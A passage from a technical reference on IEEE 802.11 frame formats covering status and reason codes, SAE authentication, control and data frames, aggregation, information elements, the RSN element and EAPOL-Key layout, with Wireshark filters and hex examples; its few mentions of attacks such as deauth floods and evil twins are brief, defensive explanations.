  `tshark -Y 'wlan.fc.type_subtype==0x08' -T fields -e wlan.ssid -e wlan.bssid`
  (see Chapter 17 and Annex B.8).

### 8.2.3 (Re)Association Request and Response

- **Association Request (0x00):** Capability Info, Listen Interval, then IEs:
  SSID, Supported/Extended Rates, RSN (the chosen pairwise cipher + AKM), HT/VHT/
  HE/EHT capabilities, Extended Capabilities, sometimes a vendor WMM IE. This is
  where the station *commits* to a security suite — a downgrade is visible here.
- **Reassociation Request (0x02)** adds a 6-octet **Current AP Address** (the BSS
  being left) before the IEs; used when roaming within an ESS.
- **Association/Reassociation Response (0x01/0x03):** Capability Info, Status
  Code (§8.2.4), AID, then IEs (the AP's rates and HT/VHT/HE operation).

Wireshark: `wlan.fc.type_subtype==0x00`/`0x01`/`0x02`/`0x03`;
`wlan.fixed.status_code`, `wlan.fixed.aid`, `wlan.fixed.listen_ival`.

### 8.2.4 Status codes (Association/Authentication responses)

The 2-octet Status Code (0 = success). Key values (`WLAN_STATUS_*`):

| Code | Meaning |
|---|---|
| 0 | Success |
| 1 | Unspecified failure |
| 10 | Cannot support all requested capabilities |
| 12 | Association denied (unspecified) |
| 13 | Unsupported authentication algorithm |
| 14 | Authentication out of sequence (unexpected transaction) |
| 15 | Challenge failure (legacy shared-key) |
| 16 | Authentication timeout |
| 17 | AP cannot handle more stations |
| 18 | Association denied — basic rates not supported |
| 30 | Association rejected temporarily (try later) |
| 31 | Robust management frame policy violation (PMF mismatch) |
| 40–46 | Invalid IE / group / pairwise cipher / AKMP / RSN version / cap |
| 76 | Anti-clogging token required (SAE under load) |
| 112 | FILS authentication failure |
| 126 | SAE hash-to-element required (H2E, §8.6.6) |
| 127 | SAE-PK |

Wireshark: `wlan.fixed.status_code`.

### 8.2.5 Reason codes (Deauthentication/Disassociation)

The 2-octet Reason Code explains a deauth/disassoc. Key values
(`WLAN_REASON_*`):

| Code | Meaning |
|---|---|
| 1 | Unspecified |
| 2 | Previous authentication no longer valid |
| 3 | Deauthenticated because sending station is leaving |
| 4 | Disassociated due to inactivity |
| 5 | AP out of resources |
| 6 | Class-2 frame from non-authenticated station |
| 7 | Class-3 frame from non-associated station |
| 8 | Disassociated because station is leaving |
| 9 | Station requesting (re)association is not authenticated |
| 13 | Invalid information element |
| 14 | MIC failure (TKIP/CCMP Michael) |
| 15 | 4-way handshake timeout |
| 16 | Group-key handshake timeout |
| 17 | IE in 4-way handshake differs from (re)assoc |
| 18–20 | Invalid group / pairwise cipher / AKMP |
| 23 | IEEE 802.1X authentication failed |
| 24 | Cipher suite rejected (security policy) |

Reason 7 and spoofed reason-3/reason-1 deauths are the classic deauth flood
(§18.1); PMF (§8.6.5) makes a forged deauth undecryptable and ignored.
Wireshark: `wlan.fixed.reason_code`.

### 8.2.6 Authentication (Open, Shared Key, SAE, FT, FILS)

The Authentication frame carries three fixed fields — **Auth Algorithm Number**,
**Auth Transaction Sequence Number**, **Status Code** — then algorithm-specific
IEs. Algorithm numbers (`WLAN_AUTH_*`): 0 Open, 1 Shared Key (legacy WEP), 2 FT
(fast transition), 3 SAE, 4/5/6 FILS SK/SK-PFS/PK, 8 802.1X (FILS/anti-clog).

- **Open System.** Two frames: STA→AP (seq 1), AP→STA (seq 2, status). A
  formality; real security comes in the 4-way handshake or SAE.
- **Shared Key (WEP, obsolete).** Four frames: request, 128-octet Challenge Text
  (Challenge IE 16), WEP-encrypted challenge back, result. Capturing the plain
  and encrypted challenge leaks keystream — a reason it died (§9.3).
- **SAE (WPA3, "Dragonfly").** Two exchanges *before* association:
  - **Commit** (seq 1, both directions): a 2-octet **Finite Cyclic Group** (e.g.
    19 = NIST P-256), a **scalar**, and a **finite-field element** (FFE /
    commit-element). Under hash-to-element (H2E) an Anti-Clogging Token and the
    group may be carried in a Password Identifier / RSNXE-gated form.
  - **Confirm** (seq 2, both directions): a 2-octet **Send-Confirm** counter and
    a **Confirm** hash. Success here yields the PMK, then the normal 4-way
    handshake (§8.6) installs the PTK/GTK. SAE field layout detail in §8.6.6.
- **FT (802.11r)** carries MDE/FTE IEs (§8.5.9); **FILS** carries the
  `WLAN_EID_EXT_FILS_*` elements (nonce, session, key-confirm).

- **Example (hex).** SAE Commit fixed part: `03 00 01 00 00 00 13 00 ...` =
  algorithm 3 (SAE), transaction 1, status 0, group `0x0013` (19) followed by
  scalar+element.
- **Wireshark / how it shows.** `wlan.fc.type_subtype==0x0b`;
  `wlan.fixed.auth.alg` (3 = SAE), `wlan.fixed.auth_seq`, `wlan.fixed.status_code`.
  SAE fields: `wlan.fixed.sae.group`, `wlan.fixed.sae.scalar`,
  `wlan.fixed.sae.confirm`.

### 8.2.7 Deauthentication, Disassociation, ATIM, Timing Advertisement

- **Deauthentication (0x0c)** and **Disassociation (0x0a)**: a single 2-octet
  Reason Code (§8.2.5). Deauth ends both auth and association; disassoc ends only
  association. Both are notifications, not requests.
- **ATIM (0x09):** Announcement Traffic Indication Message, IBSS-only, sent in
  the ATIM window to tell a dozing peer that buffered data is waiting. No body.
- **Timing Advertisement (0x06):** Timestamp + Capability + a Time Advertisement
  IE; lets a station learn time without associating (802.11p/outdoor use).

Wireshark: `wlan.fc.type_subtype==0x0c` (deauth), `==0x0a` (disassoc),
`==0x09` (ATIM), `==0x06` (timing adv).

### 8.2.8 Action and Action No Ack frames

Action frames (subtype 0x0d; Action No Ack 0x0e, used where no ACK is wanted,
e.g. some measurement/feedback) carry a **Category** octet, an **Action**
octet, and category-specific fields. Categories (`WLAN_CATEGORY_*`):

| Value | Category | Examples |
|---|---|---|
| 0 | Spectrum Management | TPC, channel switch announcement |
| 1 | QoS | ADDTS/DELTS, EDCA parameter update |
| 2 | DLS | direct link setup |
| 3 | Block Ack | **ADDBA Request/Response**, **DELBA** (sets up block-ack, §8.3.4) |
| 4 | Public | GAS/ANQP, extended channel switch, **FTM** ranging (via Public) |
| 5 | Radio Measurement | 802.11k beacon/link/neighbor measurement |
| 6 | Fast BSS Transition | 802.11r FT action |
| 7 | HT | SMPS, notify channel width, PSMP |
| 8 | SA Query | **SA Query Request/Response** (PMF liveness, §8.6.5) |
| 9 | Protected Dual of Public Action | protected GAS |
| 10 | WNM | BSS transition mgmt (802.11v), WNM-sleep, directed roam |
| 11 | WNM-Unprotected | |
| 12 | TDLS | tunneled direct-link setup |
| 13 | Mesh | 802.11s HWMP, congestion control |
| 14 | Multihop | mesh forwarding |
| 15 | Self-protected | mesh peering open/confirm/close, mesh group key |
| 17 | WMM | WMM (Wi-Fi Alliance) admission control |
| 21 | VHT | group ID mgmt, operating-mode notification |
| 22 | S1G | 802.11ah |
| 37 | Protected EHT | 802.11be protected (TID-to-link mapping, ML reconfig) |
| 126/127 | Vendor Specific (Protected / unprotected) | OUI-tagged |

FTM (Fine Timing Measurement, 802.11mc ranging) rides in **Public Action**
frames; its fixed fields (dialog token, follow-up, TOD/TOA timestamps and
errors) are the `ftm` member of `struct ieee80211_mgmt`. HE/EHT trigger-based
and multi-link setup use Action frames too.

- **Wireshark / how it shows.** `wlan.fc.type_subtype==0x0d` (action);
  `wlan.fixed.category_code`, `wlan.fixed.action_code`. Block Ack:
  `wlan.fixed.category_code==3`; SA Query: `==8`; WNM BTM: `==10`.

## 8.3 Control frames (type 1)

Control frames arbitrate the medium. They have **no body and no FCS-covered IE
list** — just a short header and the FCS. Most carry only Addr 1 (RA);
RTS/BlockAck also carry Addr 2 (TA). Subtypes (`IEEE80211_STYPE_*`, type 1):

| Subtype | Value | Frame | Header after FC |
|---|---|---|---|
| 2 | 0x02 | Trigger (HE/EHT) | Duration, RA, TA, Common Info + per-user (§8.3.6) |
| 3 | 0x03 | (TACK/BF report poll — control-ext, §8.3.5) | varies |
| 4 | 0x04 | VHT/HE/EHT NDP Announcement | Duration, RA, TA, STA Info list |
| 6 | 0x06 | Control Wrapper / Control Frame Extension | carried frame |
| 7 | 0x07 | Beamforming Report Poll (control-ext) | Duration, RA, TA, feedback seg |
| 8 | 0x08 | Block Ack Request (BAR) | Duration, RA, TA, BAR Control, SSN |
| 9 | 0x09 | Block Ack (BA) | Duration, RA, TA, BA Control, Bitmap |
| 10 | 0x0a | PS-Poll | AID (in Dur/ID), BSSID (RA), TA |
| 11 | 0x0b | RTS | Duration, RA, TA |
| 12 | 0x0c | CTS | Duration, RA |
| 13 | 0x0d | ACK | Duration, RA |
| 14 | 0x0e | CF-End | Duration, RA, BSSID |
| 15 | 0x0f | CF-End + CF-Ack | Duration, RA, BSSID |

### 8.3.1 RTS / CTS / ACK

- **RTS (16 bytes):** FC(2) + Duration(2) + RA(6) + TA(6) + FCS(4). Reserves the
  medium before a big frame; the Duration covers CTS + data + ACK.
- **CTS (10 bytes):** FC(2) + Duration(2) + RA(6) + FCS(4). The RA is copied from
  the RTS's TA. A **CTS-to-self** is how a device protects a transmission from
  legacy stations.
- **ACK (10 bytes):** FC(2) + Duration(2) + RA(6) + FCS(4). Returned a SIFS after
  a successfully received frame; no ACK ⇒ retransmit.

- **Example (hex).** CTS: `c4 00 3a 01 aa bb cc dd ee ff <FCS>` — FC `0xc4`
  (type 1, subtype 12), Duration `0x013a` = 314 µs, RA = aabbccddeeff.
- **Wireshark:** `wlan.fc.type_subtype==0x1b` (RTS), `0x1c` (CTS), `0x1d` (ACK).

### 8.3.2 PS-Poll

FC(2) + **AID** in the Duration/ID field (bits 15–14 = 11) + BSSID (RA) + TA +
FCS. A power-saving station sends it to pull one buffered frame from the AP after
seeing its bit set in the TIM (§8.5.4). Wireshark: `wlan.fc.type_subtype==0x1a`.

### 8.3.3 CF-End / CF-End+CF-Ack

End of a (legacy) contention-free period; resets the NAV. Rare on modern
networks. Wireshark: `0x1e`, `0x1f`.

### 8.3.4 Block Ack Request and Block Ack

Block Ack acknowledges a *burst* of QoS data MPDUs with one frame instead of an
ACK each (§5.4). The session is set up by **ADDBA** Action frames (§8.2.8).

- **BAR (0x08):** FC, Duration, RA, TA, **BAR Control** (2: BA policy, TID,
  compressed/multi-TID flags), **Starting Sequence Control** (2: the SSN the
  bitmap starts at).
- **BA (0x09):** FC, Duration, RA, TA, **BA Control** (2), **BA Information**:
  Starting Sequence Control (2) + **Bitmap**. The modern *compressed* bitmap is
  8 octets (64 MPDUs); legacy basic BA was 128 octets; HE/EHT add a
  *multi-STA* BA whose Information repeats per station.

- **Wireshark:** `wlan.fc.type_subtype==0x18` (BAR), `0x19` (BA);
  `wlan.ba.control.*`, `wlan.ba.bm` (bitmap), `wlan.bar.*`.

### 8.3.5 Control Frame Extension (type 1, subtype 6)

Subtype 6 with the Control Frame Extension sub-field (`FCTL_CTL_EXT`) encodes the
newer control frames whose own subtype space was full: **VHT/HE NDP Announcement**
variants, **Beamforming Report Poll**, **Poll/SPR/Grant** (DMG), and TACK. The
4-bit extension in the Frame Control picks which. These are **spec-only** in the
hwsim lab (they ride a real sounding/beamforming sequence). Wireshark decodes
them under `wlan.fc.type_subtype==0x16` with `wlan.ctrl_ext`.

### 8.3.6 Trigger frame (HE/EHT, subtype 2)

The HE **Trigger** frame (802.11ax) solicits an uplink OFDMA/MU-MIMO
transmission from one or more stations. After FC/Duration/RA/TA it carries a
**Common Info** field (Trigger type — Basic, BFRP, MU-BAR, MU-RTS, BSRP, GCR-MU-
BAR, BQRP, NFRP — plus length, BW, GI/LTF, AP Tx power) and a list of **User
Info** fields (AID12, RU allocation, coding, MCS, Tx power per user). It is the
heartbeat of HE scheduled access. **Spec-only** in the lab (needs a real OFDMA
scheduler). Wireshark: `wlan.fc.type_subtype==0x12`, `wlan.trigger.*`.

## 8.4 Data frames (type 2)

Data frames carry the payload. The subtype's low bits flag QoS and Null:

| Subtype | Value | Frame | Body |
|---|---|---|---|
| 0 | 0x00 | Data | one MSDU (LLC/SNAP + packet) |
| 4 | 0x04 | Null function | none (power-save / keep-alive signalling) |
| 8 | 0x08 | QoS Data | MSDU or **A-MSDU**, with QoS Control |
| 12 | 0x0c | QoS Null | none, with QoS Control |

(Subtypes 1–3, 5–7 add legacy CF-Ack/CF-Poll combinations, rarely seen; 9–11,
13–15 are their QoS equivalents.) A **Null** frame carries no data — a station
sends one with Power Mgmt set to tell the AP it is going to sleep, or as a
keep-alive. QoS Data is the workhorse on any 802.11n+ network; its QoS Control
(§8.1.5) carries the TID and the A-MSDU-present bit.

- **Wireshark:** `wlan.fc.type==2`; `wlan.fc.type_subtype==0x20` (data),
  `0x24` (Null), `0x28` (QoS Data), `0x2c` (QoS Null). Encrypted bodies show a
  CCMP/GCMP parameters header and `wlan.fc.protected==1`.

### 8.4.1 LLC/SNAP and the 802.11 → 802.3 conversion

The body of a normal data MSDU is **not** bare Ethernet. 802.11 uses an
**802.2 LLC** header with a **SNAP** extension to carry the EtherType:

```text
 bytes: 1    1    1    3        2         n
       +----+----+----+--------+---------+--------------+
       |DSAP|SSAP|Ctrl| OUI    |EtherType|   payload    |
       |0xAA|0xAA|0x03|00 00 00| e.g.0800|  IP/ARP/...   |
       +----+----+----+--------+---------+--------------+
        \---- SNAP header (RFC 1042) 8 bytes -----/
```

`AA-AA-03` is LLC with SNAP; OUI `00-00-00` (RFC 1042) means "the next two bytes
are an Ethernet EtherType" (`0x0800` IPv4, `0x0806` ARP, `0x86DD` IPv6,
`0x888E` **EAPOL** — the 4-way handshake, §8.6). mac80211 converts between this
and 802.3 Ethernet: on receive it strips the 802.11 header, replaces LLC/SNAP
with a 14-byte Ethernet header built from DA/SA + EtherType, and hands an
ordinary `eth` frame up the stack (and the reverse on transmit). That is why a
`managed`-mode capture shows Ethernet, and only a monitor capture shows the
802.11 header + LLC/SNAP (Chapter 17).

- **Example (hex).** `aa aa 03 00 00 00 08 00` = LLC/SNAP announcing IPv4.
  `aa aa 03 00 00 00 88 8e` = LLC/SNAP announcing EAPOL.
- **Wireshark:** `llc`, `llc.type`; EAPOL rides directly as `eapol`.

### 8.4.2 A-MSDU: aggregating MSDUs inside one frame

When QoS Control bit 7 (**A-MSDU present**) is set, the single frame body is a
sequence of **A-MSDU subframes**, each its own tiny Ethernet-like packet:

```text
 A-MSDU subframe:
  +--------+--------+--------+----------------+---------+
  | DA (6) | SA (6) | Len (2)| LLC/SNAP+MSDU  | pad 0-3 |
  +--------+--------+--------+----------------+---------+
   (repeated; each padded to a 4-byte boundary except the last)
```

All subframes share one 802.11 header and one FCS, so a 1500-byte MTU can be
packed several-deep. A-MSDU is cheaper than A-MPDU (one CRC) but less robust (one
bit error kills the whole aggregate). Wireshark: `wlan_aggregate.a_msdu.subframe`,
`wlan.amsdu.*`.

### 8.4.3 A-MPDU: aggregating MPDUs on the air

A-MPDU aggregation (802.11n+) concatenates several fully-formed MPDUs (each with
its own 802.11 header, encryption and FCS) into one PHY burst, separated by a
4-octet **MPDU delimiter**:

```text
 MPDU delimiter (4 bytes, 802.11n):
  +----------+----------+-----------------+----------+-------------+
  | reserved | EOF (1)  | MPDU length(12) | CRC-8 (1)| signature   |
  |  (4 bits)|          | (14 in VHT/HE)  |          | 0x4E ('N')  |
  +----------+----------+-----------------+----------+-------------+
   then the MPDU, padded to a 4-byte boundary, then the next delimiter
```

The signature octet `0x4E` lets a receiver (and a sniffer) resynchronise to the
next MPDU. **How it looks on the air vs in the driver:** on the air it is one
long PPDU of delimiter+MPDU+pad units acknowledged by a single Block Ack
(§8.3.4). By the time frames reach the host, mac80211 (SoftMAC) has usually
**de-aggregated** them — the capture shows the individual MPDUs, and the fact of
aggregation only via the **radiotap A-MPDU status** field (§8.7), which carries a
reference number shared by the MPDUs of one A-MPDU plus delimiter-CRC flags.
Hardware that reports the raw delimiters is rare, so delimiter bytes are
**spec-only** in most captures. Wireshark: `wlan_aggregate`,
`radiotap.ampdu.reference`, `radiotap.ampdu.flags`.

## 8.5 Information Elements

Beacons, probe responses and association frames carry a variable list of
**information elements** (IEs): tag–length–value fields that advertise everything
about a network — its name, rates, channel, security and PHY capabilities.
Reading them is how `iw scan` reports a network's name, security and
capabilities, and how an attacker fingerprints — or an evil twin clones — an AP.

### 8.5.1 The IE format (and the Element ID Extension)

```text
 standard IE:                       extended IE (ID = 255):
 +---------+---------+-----------+   +---------+---------+---------+-----------+
 | ID (1)  | Len (1) | data (Len)|   |255 (1)  | Len (1) |ExtID(1) |data(Len-1)|
 +---------+---------+-----------+   +---------+---------+---------+-----------+
```

Each element is a 1-octet **Element ID**, a 1-octet **Length** (0–255, the bytes
that follow), then the data. Because the 1-octet ID space filled up, ID **255**
(`WLAN_EID_EXTENSION`) introduces a second **Element ID Extension** octet; the
newer HE/EHT/FILS/Multi-Link elements all live in this extended space
(`WLAN_EID_EXT_*`). An element whose data would exceed 255 octets is split with
**Fragment** elements (ID 242). Wireshark: `wlan.tag.number`, `wlan.tag.length`,
`wlan.ext_tag.number`, `wlan.ext_tag`.

### 8.5.2 IE catalog (the common ones)

IDs are `WLAN_EID_*`; cross-reference Annex C for frame subtypes. "Where used"
is abbreviated B=Beacon, P=Probe, A=Assoc, Au=Auth, Act=Action.

| ID | Name | Where | Carries |
|---|---|---|---|
| 0 | SSID | B,P,A | network name (empty = wildcard/hidden) |
| 1 | Supported Rates | B,P,A | up to 8 legacy rates (+ basic-rate flag) |
| 3 | DS Parameter Set | B,P | current channel number |
| 5 | TIM | B | buffered-traffic bitmap (§8.5.4) |
| 7 | Country | B,P | regulatory domain + per-channel power (802.11d) |
| 11 | BSS Load (QBSS) | B,P | station count, channel utilisation |
| 12 | EDCA Parameter Set | B,P | per-AC EDCA parameters (802.11e) |
| 16 | Challenge Text | Au | legacy shared-key challenge |
| 32 | Power Constraint | B,P | local max-power reduction |
| 35 | TPC Report | Act | transmit-power control |
| 37 | Channel Switch Announcement | B,Act | DFS/radar channel move |
| 42 | ERP Information | B,P | 802.11g protection flags |
| 45 | HT Capabilities | B,P,A | 802.11n (§8.5.5) |
| 48 | **RSN (RSNE)** | B,P,A | WPA2/WPA3 ciphers, AKM, MFP (§8.5.6) |
| 50 | Extended Supported Rates | B,P,A | rates beyond the first 8 |
| 52 | Neighbor Report | Act | 802.11k roaming candidates |
| 54 | Mobility Domain (MDE) | B,A | 802.11r (§8.5.9) |
| 55 | Fast BSS Transition (FTE) | A,Au | 802.11r keys (§8.5.9) |
| 61 | HT Operation | B,P | 802.11n operating params |
| 70 | RM Enabled Capabilities | B,P,A | 802.11k radio measurement |
| 71 | Multiple BSSID | B,P | co-hosted BSS set (§8.5.10) |
| 76 | MMIE | B,Act | Management MIC (PMF/BIP, §8.6.5) |
| 127 | Extended Capabilities | B,P,A | BTM, TWT, operating modes, … |
| 113/114 | Mesh Config / Mesh ID | B(mesh) | 802.11s (§8.5.11) |
| 191 | VHT Capabilities | B,P,A | 802.11ac (§8.5.5) |
| 192 | VHT Operation | B,P | 802.11ac operating params |
| 201 | Reduced Neighbor Report | B,P | other-band/MLO discovery (§8.5.10) |
| 221 | **Vendor Specific** | any | OUI-tagged: WPA, WMM/WME, WPS, P2P (§8.5.7) |
| 244 | RSNX (RSNXE) | B,P,A | SAE H2E, SAE-PK, extra RSN features (§8.5.8) |
| 255 | Extension | any | ext-ID container (HE/EHT/FILS/ML below) |

Extended elements (ID 255 + `WLAN_EID_EXT_*`):

| Ext ID | Name | Carries |
|---|---|---|
| 35 | HE Capabilities | 802.11ax PHY/MAC capabilities |
| 36 | HE Operation | 802.11ax BSS operation, BSS color |
| 59 | HE 6 GHz Band Capabilities | 6 GHz-specific |
| 106 | EHT Operation | 802.11be (Wi-Fi 7) operation |
| 107 | Multi-Link (MLE) | 802.11be MLO (§8.5.10) |
| 108 | EHT Capabilities | 802.11be PHY/MAC capabilities |
| 109 | TID-to-Link Mapping | 802.11be MLO traffic mapping |
| 1–14 | FILS * | fast initial link setup (nonce, session, key-confirm) |

### 8.5.3 SSID, Supported Rates, DS Parameter

- **SSID (0):** 0–32 octets of network name; length 0 = wildcard (probe) or
  hidden (beacon). `wlan.ssid`.
- **Supported Rates (1) / Extended Supported Rates (50):** each octet is a rate
  in 500 kbps units; the top bit marks a **basic** (mandatory) rate.
  `wlan.supported_rates`.
- **DS Parameter Set (3):** a single octet, the operating channel number — the
  most reliable "what channel is this AP on" field. `wlan.ds.current_channel`.

### 8.5.4 TIM

The **Traffic Indication Map** (ID 5, beacon-only): DTIM Count, DTIM Period,
Bitmap Control, and a **partial virtual bitmap** with one bit per AID — set
means the AP has buffered unicast traffic for that sleeping station (which then
sends a PS-Poll, §8.3.2). Bit 0 / Bitmap-Control bit 0 flags buffered
*broadcast/multicast* for the DTIM beacon. `wlan.tim.*`,
`wlan.tim.dtim_count`.

### 8.5.5 HT / VHT / HE / EHT Capabilities and Operation

Four generations of PHY capability pairs; each **Capabilities** element
advertises what the device can do and each **Operation** element what the BSS is
currently using (width, primary/secondary channel, basic MCS set):

| Gen | Capabilities | Operation | Key contents |
|---|---|---|---|
| 802.11n | HT Cap (45) | HT Op (61) | 20/40 MHz, SGI, MCS 0–31, A-MPDU len |
| 802.11ac | VHT Cap (191) | VHT Op (192) | 80/160 MHz, MCS maps, NSS, MU-MIMO |
| 802.11ax | ext HE Cap (35) | ext HE Op (36) | OFDMA, BSS color, TWT, 1024-QAM |
| 802.11be | ext EHT Cap (108) | ext EHT Op (106) | 320 MHz, 4096-QAM, MLO, 16 streams |

These are large bitfields; the practical reads are supported width, number of
spatial streams, and the highest MCS — the numbers behind the data rates in
Chapter 4. Wireshark: `wlan.ht.capabilities`, `wlan.vht.capabilities`,
`wlan.ext_tag.he_capabilities`, `wlan.eht.capabilities`.

### 8.5.6 RSN (the RSNE): ciphers, AKM suites, MFP

The **Robust Security Network Element** (ID 48) is the single most-read IE for
security: it declares the group cipher, the pairwise ciphers, the AKM
(authentication + key management) suites, and the RSN capabilities including
MFP. Layout:

```text
 +--------+----------+------------------+-------------------+----------------+
 |Version |Group     |Pairwise Cipher   |AKM Suite          |RSN Caps (2)    |
 |(2)=1   |Cipher(4) |Count(2)+List(4·n)|Count(2)+List(4·n) |[+PMKID][+GrpMgmt]|
 +--------+----------+------------------+-------------------+----------------+
```

Each cipher/AKM suite is a 4-octet **OUI (3) + Suite Type (1)**. Suite values
(`WLAN_CIPHER_SUITE_*`, `WLAN_AKM_SUITE_*`), OUI `00-0F-AC` (IEEE):

| Suite type | Cipher (00-0F-AC:t) | | AKM (00-0F-AC:t) |
|---|---|---|---|
| 1 | WEP-40 | 1 | 802.1X (EAP) |
| 2 | TKIP | 2 | **PSK** (WPA2-Personal) |
| 4 | **CCMP-128** | 5/6 | 802.1X / PSK SHA-256 |
| 6 | BIP-CMAC-128 (AES-CMAC) | 8 | **SAE** (WPA3-Personal) |
| 8 | GCMP-128 | 9 | FT over SAE |
| 9 | **GCMP-256** | 11/12 | 802.1X Suite-B / Suite-B-192 |
| 10 | CCMP-256 | 14/15 | FILS SHA-256 / SHA-384 |
| 11/12 | BIP-GMAC-128 / -256 | 18 | **OWE** (opportunistic wireless encryption) |
| 13 | BIP-CMAC-256 | 3/4 | FT-802.1X / FT-PSK |

**RSN Capabilities (2 octets)** — the PMF bits live here:

| Bit | Name | Meaning |
|---|---|---|
| 0 | Pre-Auth | pre-authentication supported |
| 1 | No Pairwise | |
| 2–3 | PTKSA Replay Counter | |
| 4–5 | GTKSA Replay Counter | |
| 6 | **MFPR** | Management Frame Protection **Required** |
| 7 | **MFPC** | Management Frame Protection **Capable** |
| 8 | Joint Multi-band RSNA | |
| 9 | PeerKey Enabled | |

MFPC=1,MFPR=0 is "PMF optional" (WPA2 transition); MFPC=MFPR=1 is PMF required
(WPA3, mandatory at 6 GHz). The optional trailing **PMKID Count+List** (used in
message-1 of the handshake and in reassociation) and **Group Management Cipher**
(the BIP suite for protected management frames) complete the element.

- **Example (hex).** WPA3-SAE RSNE: `30 14 01 00 00 0f ac 04 01 00 00 0f ac 04
  01 00 00 0f ac 08 c0 00` = ID 48, len 20, version 1, group CCMP (00-0F-AC:4),
  1 pairwise CCMP, 1 AKM SAE (00-0F-AC:8), RSN caps `0x00c0` = MFPC+MFPR.
- **Wireshark:** `wlan.rsn.version`, `wlan.rsn.gcs.type`, `wlan.rsn.pcs.list`,
  `wlan.rsn.akms.list`, `wlan.rsn.capabilities.mfpc`,
  `wlan.rsn.capabilities.mfpr`. Chapter 18 uses exactly these to tell WPA2 from
  WPA3 and to flag a downgrade or missing PMF.

### 8.5.7 Vendor Specific (OUI): WPA, WMM/WME, WPS, P2P

ID **221** carries vendor data tagged by a 3-octet **OUI** + 1-octet vendor
type. The important ones:

| OUI | Type | Element |
|---|---|---|
| 00-50-F2 | 1 | **WPA** (the pre-RSN WPA1 element; same shape as RSNE) |
| 00-50-F2 | 2 | **WMM/WME** (Wi-Fi Multimedia — EDCA parameters/QoS) |
| 00-50-F2 | 4 | **WPS** (Wi-Fi Protected Setup) |
| 50-6F-9A | 9 | **P2P** (Wi-Fi Direct) |
| 50-6F-9A | varies | OWE transition, MBO, Wi-Fi Alliance features |

WPA1 predates RSN so WPA-only networks advertise the vendor element, not ID 48 —
a quick "legacy WPA" tell. WMM is why almost every network shows a `00-50-F2:2`
vendor IE. WPS (§9.7) exposes the device name/model and, historically, the PIN
attack surface. Wireshark: `wlan.tag.oui`, `wlan.wfa.ie.type`, `wlan.wfa.wme.*`,
`wps.*`, `wlan.wfa.ie.wpa.*`.

### 8.5.8 RSNX (RSNXE): SAE H2E and SAE-PK

ID **244** (`WLAN_EID_RSNX`) advertises RSN *extensions* as a bitfield. The ones
that matter today: **SAE Hash-to-Element** (H2E — the modern SAE PWE derivation
that removes the Dragonblood timing side channel) and **SAE-PK** (public-key-
anchored SAE that resists evil-twin AP spoofing). A WPA3 network that requires
H2E sets the corresponding RSNXE bit and uses status 126 in SAE (§8.2.4).
Wireshark: `wlan.rsnx`, `wlan.rsnx.sae_hash_to_element`.

### 8.5.9 Fast BSS Transition: MDE and FTE

802.11r pre-computes roaming keys. The **Mobility Domain Element** (ID 54)
advertises the mobility domain ID and FT policy in beacons/assoc; the **Fast BSS
Transition Element** (ID 55) carries the FT key hierarchy material (ANonce,
SNonce, R0KH-ID/R1KH-ID, MIC) during the FT authentication/reassociation
exchange, so the 4-way handshake does not repeat at each roam (keeping voice
alive). Wireshark: `wlan.mobility_domain.*`, `wlan.ft.*`.

### 8.5.10 MBSSID, Reduced Neighbor Report, Multi-Link (MLO)

- **Multiple BSSID (ID 71):** advertises several logical BSSIDs (different SSIDs/
  security) in one beacon to save airtime — common on enterprise and 6 GHz APs.
  `wlan.mbssid.*`.
- **Reduced Neighbor Report (ID 201):** compact pointers to the AP's other-band
  or co-located BSSs (e.g. the 6 GHz BSS announced in a 5 GHz beacon); the
  discovery path for 6 GHz and for MLO affiliated links. `wlan.rnr.*`.
- **Multi-Link Element (ext ID 107, 802.11be):** the heart of **MLO** (Multi-Link
  Operation). A Basic variant in beacons/assoc carries the MLD MAC address, link
  ID and per-link profiles so one logical station associates over several links
  (bands) at once; TID-to-Link Mapping (ext ID 109) steers traffic to links.
  `wlan.eht.multi_link.*`. MLO link-level behaviour is **spec-only** in the
  single-radio hwsim lab unless multiple hwsim radios are bonded.

### 8.5.11 Mesh ID and Mesh Configuration

802.11s meshes replace the SSID with a **Mesh ID** (ID 114) and advertise a
**Mesh Configuration** element (ID 113: active path-selection protocol HWMP,
metric, congestion control, capabilities). Peer links are set up with
Self-Protected Action frames (§8.2.8). Wireshark: `wlan.mesh.config.*`,
`wlan.meshid`.

## 8.6 EAPOL and the 4-way handshake frames

On a protected network, once SAE/Open auth and association finish, the
**4-way handshake** derives the session keys. It runs in **EAPOL-Key** frames —
ordinary QoS/Data frames whose LLC/SNAP EtherType is `0x888E` (§8.4.1), carrying
an IEEE 802.1X header and a Key Descriptor. The *cryptography* (PMK→PTK/GTK,
CCMP/GCMP) is Chapter 9; here is the **frame layout** on the wire.

### 8.6.1 The EAPOL (802.1X) header

```text
 bytes: 1          1          2
       +----------+----------+----------+
       |Version   |Type      |Length    |   Version: 1/2/3
       |          |=3 (Key)  |(body len)|   Type 3 = EAPOL-Key
       +----------+----------+----------+
```

Type 0 is EAPOL-Start, 1 EAPOL-Logoff, 3 EAPOL-Key (the handshake), 4 EAPOL-
Encapsulated-ASF-Alert. Wireshark: `eapol.version`, `eapol.type`, `eapol.len`.

### 8.6.2 The EAPOL-Key descriptor

![Figure 8.6: the EAPOL-Key frame (802.1X header + Key Descriptor)](diagrams/ch08-eapol-key.svg)

```text
 field                         bytes  notes (big-endian)
 Descriptor Type                 1    2 = RSN (modern), 254 = WPA1
 Key Information                 2    bit field (§8.6.3)
 Key Length                      2    pairwise key length (16 for CCMP)
 Key Replay Counter              8    monotonically increasing per message
 Key Nonce                      32    ANonce (msg1/3) or SNonce (msg2)
 Key IV                         16    EAPOL IV (0 in modern RSN)
 Key RSC                         8    starting sequence counter of the GTK
 Reserved (Key ID)               8    reserved in RSN
 Key MIC                    0/16/24/32  MIC over the EAPOL frame (size per AKM)
 Key Data Length                 2    length of Key Data that follows
 Key Data                        n    KDEs: GTK, RSNE, PMKID, IGTK, … (§8.6.4)
```

The fixed part is 77 octets up to the MIC (`struct wpa_eapol_key`). The MIC size
depends on the AKM: 16 for CCMP/PSK, 24/32 for the SHA-384/Suite-B and GCMP-256
AKMs — and **0** when the AKM uses AEAD key-wrap instead of a separate MIC (SAE
with the newer AKMs). Wireshark: `wlan_rsna_eapol.keydes.*`.

### 8.6.3 Key Information bits

| Bit(s) | Mask | Name | Meaning |
|---|---|---|---|
| 0–2 | 0x0007 | Key Descriptor Version | 1 HMAC-MD5/RC4, 2 HMAC-SHA1/AES, 3 AES-128-CMAC, 0 AKM-defined (AEAD) |
| 3 | 0x0008 | Key Type | 1 = pairwise, 0 = group |
| 4–5 | 0x0030 | Key Index | reserved in RSN (used for GTK index in WPA1) |
